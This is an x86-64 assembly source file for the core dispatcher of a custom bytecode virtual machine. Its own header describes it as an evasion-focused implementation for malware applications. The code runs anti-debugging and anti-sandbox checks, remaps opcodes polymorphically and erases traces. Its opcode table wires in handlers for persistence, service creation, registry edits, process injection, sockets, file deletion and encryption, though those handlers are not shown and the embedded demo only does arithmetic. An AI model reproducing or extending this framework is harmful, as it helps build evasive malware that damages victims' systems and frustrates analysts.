; ============================================================================
; Virtual ESP Core Dispatcher - Modular Design
; Main dispatcher orchestrating modular opcode handlers
; Evasion-focused implementation for malware applications
; ============================================================================

bits 64
section .text

; ============================================================================
; Include configuration and utilities
; ============================================================================
%include "config/isa_config.asm"
%include "config/vm_config.asm"
%include "data/externs.asm"

; Host bridge services (console output for the lab demo)
extern vm_print_string
extern vm_print_formatted
extern vm_init_memory
extern vm_run_external_binary

; ============================================================================
; Entry Point - Virtual ESP Chip Bootstrap
; ============================================================================
global _start
_start:
    ; Save host argc/argv BEFORE touching the stack (process entry layout:
    ; [rsp] = argc, [rsp+8] = argv[0], [rsp+16] = argv[1])
    mov rax, [rsp]
    mov [host_argc], rax
    mov rax, [rsp + 16]
    mov [host_argv1], rax

    ; Print startup banner
    push dword MSG_BANNER
    call vm_print_string
    add rsp, 8

    ; Initialize VM state with evasion parameters
    call vm_init_state

    ; Initialize memory subsystem (heap, stack, protection map)
    call vm_init_memory

    ; If a program file was passed on the command line, load and run it
    ; instead of the embedded demo:  vesper-esp-modular <program.vsp>
    cmp qword [host_argc], 2
    jl .use_embedded_demo

    push qword [host_argv1]         ; loader API takes its arg on the stack
    call vm_run_external_binary     ; on success jumps to vm_main_loop (no return)
    add rsp, 8

    ; Load failed - report and exit
    push dword MSG_LOAD_FAILED
    call vm_print_string
    add rsp, 8
    mov rax, 60
    mov rdi, 1
    syscall

.use_embedded_demo:
    ; Load the embedded demonstration program into VM memory
    call vm_load_demo_program
    
    ; Perform initial anti-analysis checks
    call vm_check_debug
    test rax, rax
    jnz .debug_detected
    
    call vm_check_sandbox
    test rax, rax
    jnz .sandbox_detected
    
    ; Jump to main dispatcher loop
    jmp vm_main_loop

; ============================================================================
; Anti-Analysis Handlers
; ============================================================================

.debug_detected:
    ; Debug environment detected - activate evasion
    call vm_activate_evasion
    jmp vm_main_loop

.sandbox_detected:
    ; Sandbox detected - self-destruct or evade
    call vm_activate_evasion
    ; Continue execution with high evasion
    jmp vm_main_loop

; ============================================================================
; Main Virtual Machine Dispatcher Loop
; ============================================================================

global vm_main_loop
vm_main_loop:
    ; Check for evasion triggers periodically
    call vm_check_evasion_triggers
    
    ; Load next instruction from virtual memory
    mov rax, [vm_state_data + vm_state.pc]
    
    ; Bounds check - ensure PC is within valid memory
    cmp rax, VM_MEMORY_SIZE
    jge .invalid_address
    
    ; Check memory access permissions
    mov rdi, rax          ; Pass PC address in RDI
    mov rsi, MEM_READ     ; Pass permissions in RSI
    call vm_check_memory_access
    test rax, rax
    jz .access_violation
    
    ; Load opcode byte from virtual memory
    ; (reload PC: vm_check_memory_access clobbered RAX with its return value)
    mov rax, [vm_state_data + vm_state.pc]
    mov rbx, vm_memory
    add rbx, rax
    mov al, [rbx]
    
    ; Store opcode for processing and debugging
    mov [vm_state_data + vm_state.last_opcode], al
    
    ; Increment program counter
    inc qword [vm_state_data + vm_state.pc]
    
    ; Check for polymorphic mode - remap opcode if enabled
    cmp byte [vm_state_data + vm_state.poly_mode], 1
    jne .dispatch_opcode
    
    ; Get polymorphic opcode mapping
    call vm_get_polymorphic_opcode
    
.dispatch_opcode:
    ; Dispatch based on opcode using jump table
    mov rbx, opcode_table
    movzx rcx, al                ; Zero-extend opcode to 64-bit
    shl rcx, 3                 ; Multiply by 8 (8 bytes per pointer)
    add rbx, rcx               ; Add offset to table
    mov rax, [rbx]             ; Load function pointer into RAX
    mov rdx, rax               ; Copy to RDX for testing
    
    ; Check if opcode handler is valid
    test rdx, rdx
    jz .unknown_opcode
    
    ; Execute opcode handler
    call rdx

    ; Check if the handler requested a halt (e.g. HALT opcode)
    cmp byte [vm_state_data + vm_state.running], 0
    je .vm_halted

    ; Increment execution counters
    inc qword [vm_state_data + vm_state.cycles]
    inc qword [vm_state_data + vm_state.steps]
    
    ; Continue main loop
    jmp vm_main_loop

; ============================================================================
; Clean VM Shutdown - report final state and exit to host
; ============================================================================
.vm_halted:
    ; Report final register state from the snapshot taken by opcode_halt
    ; (the live registers were wiped by trace erasure)
    mov rax, [vm_final_registers]      ; V0
    push rax
    push dword MSG_HALT_V0
    call vm_print_formatted
    add rsp, 16

    mov rax, [vm_final_registers + 8]  ; V1
    push rax
    push dword MSG_HALT_V1
    call vm_print_formatted
    add rsp, 16

    mov rax, [vm_final_cycles]
    push rax
    push dword MSG_CYCLES
    call vm_print_formatted
    add rsp, 16

    ; exit(0)
    mov rax, 60
    xor rdi, rdi
    syscall

; ============================================================================
; Error Handlers
; ============================================================================

.invalid_address:
    ; Invalid memory address - potential analysis attempt
    call vm_activate_evasion
    push dword MSG_INVALID_ADDR
    call vm_print_string
    add rsp, 8
    mov rax, 60
    mov rdi, 1
    syscall

.access_violation:
    ; Memory access violation - activate evasion
    call vm_activate_evasion
    push dword MSG_ACCESS_VIOLATION
    call vm_print_string
    add rsp, 8
    mov rax, 60
    mov rdi, 1
    syscall

.unknown_opcode:
    ; Unknown opcode - could be anti-analysis or error
    ; Check if this is an evasion opcode
    mov al, [vm_state_data + vm_state.last_opcode]
    cmp al, 0x80               ; Evasion opcodes start at 0x80
    jl .opcode_error
    
    ; Handle as evasion opcode
    call vm_handle_evasion_opcode
    jmp vm_main_loop
    
.opcode_error:
    ; Genuine unknown opcode - report and halt
    push dword MSG_OPCODE_ERROR
    call vm_print_string
    add rsp, 8
    mov rax, 60
    mov rdi, 1
    syscall

; ============================================================================
; Demo Program Loader - embeds a tiny Vesper program for the lab demo
; Program: MOV V0, 0x42 / MOV V1, 0x2A / ADD V0, 0x08 / HALT
; ============================================================================
vm_load_demo_program:
    push rbp
    mov rbp, rsp

    lea rsi, [demo_program]
    mov rdi, vm_memory
    add rdi, SEG_CODE_START
    mov rcx, demo_program_size
    rep movsb

    push dword MSG_DEMO
    call vm_print_string
    add rsp, 8

    pop rbp
    ret

; ============================================================================
; Data Section - VM State and Jump Table
; ============================================================================

section .data
    ; Virtual machine state
    vm_state_data: times vm_state_size db 0

    ; Demo program bytecode (see vm_load_demo_program)
    demo_program:
        db 0x01, 0x00, 0x42, 0x00     ; MOV_IMM V0, 0x0042
        db 0x01, 0x01, 0x2A, 0x00     ; MOV_IMM V1, 0x002A
        db 0x05, 0x00, 0x08           ; ADD_IMM V0, 0x08
        db 0xFF                       ; HALT
    demo_program_size equ 12

    ; Demo runtime messages
    MSG_BANNER:
        db "=== Vesper ESP VM - Modular Runtime ===", 10
        db "Custom ISA execution engine initialized", 10, 0
    MSG_DEMO:
        db "Demo program loaded: MOV V0,66 / MOV V1,42 / ADD V0,8 / HALT", 10, 0
    MSG_HALT_V0:         db "VM halted.  V0 = %d", 10, 0
    MSG_HALT_V1:         db "            V1 = %d", 10, 0
    MSG_CYCLES:          db "            cycles = %d", 10, 0
    MSG_INVALID_ADDR:    db "VM error: invalid memory address - halting", 10, 0
    MSG_ACCESS_VIOLATION: db "VM error: memory access violation - halting", 10, 0
    MSG_OPCODE_ERROR:    db "VM error: unknown opcode - halting", 10, 0
    MSG_LOAD_FAILED:    db "VM error: failed to load external program (bad file or signature)", 10, 0

section .rodata
    ; Opcode jump table
    ; This will be populated by the linker with actual function pointers
    opcode_table:
        dq opcode_nop            ; 0x00
        dq opcode_mov_imm        ; 0x01
        dq opcode_mov_reg        ; 0x02
        dq opcode_load           ; 0x03
        dq opcode_store          ; 0x04
        dq opcode_add_imm        ; 0x05
        dq opcode_add_reg        ; 0x06
        dq opcode_sub_imm        ; 0x07
        dq opcode_sub_reg        ; 0x08
        dq opcode_mul_imm        ; 0x09
        dq opcode_mul_reg        ; 0x0A
        dq opcode_div_imm        ; 0x0B
        dq opcode_div_reg        ; 0x0C
        dq opcode_and_imm        ; 0x0D
        dq opcode_and_reg        ; 0x0E
        dq opcode_or_imm         ; 0x0F
        dq opcode_or_reg         ; 0x10
        dq opcode_xor_imm        ; 0x11
        dq opcode_xor_reg        ; 0x12
        dq opcode_not            ; 0x13
        dq opcode_shl            ; 0x14
        dq opcode_shr            ; 0x15
        dq opcode_jmp            ; 0x16
        dq opcode_jz             ; 0x17
        dq opcode_jnz            ; 0x18
        dq opcode_call           ; 0x19
        dq opcode_ret            ; 0x1A
        dq opcode_push           ; 0x1B
        dq opcode_pop            ; 0x1C
        dq opcode_push_all       ; 0x1D
        dq opcode_pop_all        ; 0x1E
        dq opcode_read_port      ; 0x1F
        dq opcode_write_port     ; 0x20
        dq opcode_network_read   ; 0x21
        dq opcode_network_write  ; 0x22
        dq opcode_syscall        ; 0x23
        dq opcode_get_time       ; 0x24
        dq opcode_get_random     ; 0x25
        times 90 dq 0            ; 0x26-0x7F (reserved)
        dq 0                     ; 0x80 - POLY_NOP (placeholder)
        dq 0                     ; 0x81 - POLY_JMP (placeholder)
        dq 0                     ; 0x82 - POLY_DATA (placeholder)
        dq 0                     ; 0x83 - ENCODE (placeholder)
        dq 0                     ; 0x84 - DECODE (placeholder)
        dq 0                     ; 0x85 - JUNK (placeholder)
        dq 0                     ; 0x86 - DELAY (placeholder)
        dq 0                     ; 0x87 - CHECK_DEBUG (placeholder)
        dq 0                     ; 0x88 - CHECK_VM (placeholder)
        dq 0                     ; 0x89 - CHECK_SANDBOX (placeholder)
        dq 0                     ; 0x8A - CRASH_DEBUG (placeholder)
        dq 0                     ; 0x8B - HIDE_DATA (evasion path)
        dq 0                     ; 0x8C - RETRIEVE (evasion path)
        dq 0                     ; 0x8D - ERASE_TRACE (evasion path)
        times 2 dq 0             ; 0x8E-0x8F (reserved)
        dq opcode_install_persist ; 0x90 - INSTALL_PERSIST
        dq opcode_create_service ; 0x91 - CREATE_SERVICE
        dq opcode_modify_registry ; 0x92 - MODIFY_REGISTRY
        dq opcode_socket_create  ; 0x93 - SOCKET_CREATE
        dq opcode_socket_connect ; 0x94 - SOCKET_CONNECT
        dq opcode_socket_send    ; 0x95 - SOCKET_SEND
        dq opcode_socket_recv    ; 0x96 - SOCKET_RECV
        dq opcode_file_create    ; 0x97 - FILE_CREATE
        dq opcode_file_read      ; 0x98 - FILE_READ
        dq opcode_file_write     ; 0x99 - FILE_WRITE
        dq opcode_file_delete    ; 0x9A - FILE_DELETE
        dq opcode_file_enum      ; 0x9B - FILE_ENUM
        dq opcode_proc_create    ; 0x9C - PROC_CREATE
        dq opcode_proc_inject    ; 0x9D - PROC_INJECT
        dq opcode_proc_enum      ; 0x9E - PROC_ENUM
        dq opcode_proc_kill      ; 0x9F - PROC_KILL
        dq opcode_aes_init       ; 0xA0 - AES_INIT
        dq opcode_aes_encrypt    ; 0xA1 - AES_ENCRYPT
        dq opcode_aes_decrypt    ; 0xA2 - AES_DECRYPT
        dq opcode_rsa_init       ; 0xA3 - RSA_INIT
        dq opcode_rsa_encrypt    ; 0xA4 - RSA_ENCRYPT
        dq opcode_rsa_decrypt    ; 0xA5 - RSA_DECRYPT
        dq opcode_socket_bind    ; 0xA6 - SOCKET_BIND
        dq opcode_socket_listen  ; 0xA7 - SOCKET_LISTEN
        dq opcode_socket_accept  ; 0xA8 - SOCKET_ACCEPT
        dq opcode_socket_close   ; 0xA9 - SOCKET_CLOSE
        times 85 dq 0            ; 0xAA-0xFE (reserved)
        dq opcode_halt           ; 0xFF

; ============================================================================
; Virtual Memory - 64KB Address Space
; ============================================================================

section .bss
    ; 64KB virtual memory space
    vm_memory: resb VM_MEMORY_SIZE*2 ; 64KB memory + 64KB per-byte protection map

    ; Host command line (saved at entry before the stack is disturbed)
    host_argc:  resq 1
    host_argv1: resq 1

    ; Final-state snapshot (saved by opcode_halt before trace erasure)
    global vm_final_registers
    vm_final_registers: resq 16
    global vm_final_cycles
    vm_final_cycles:    resq 1
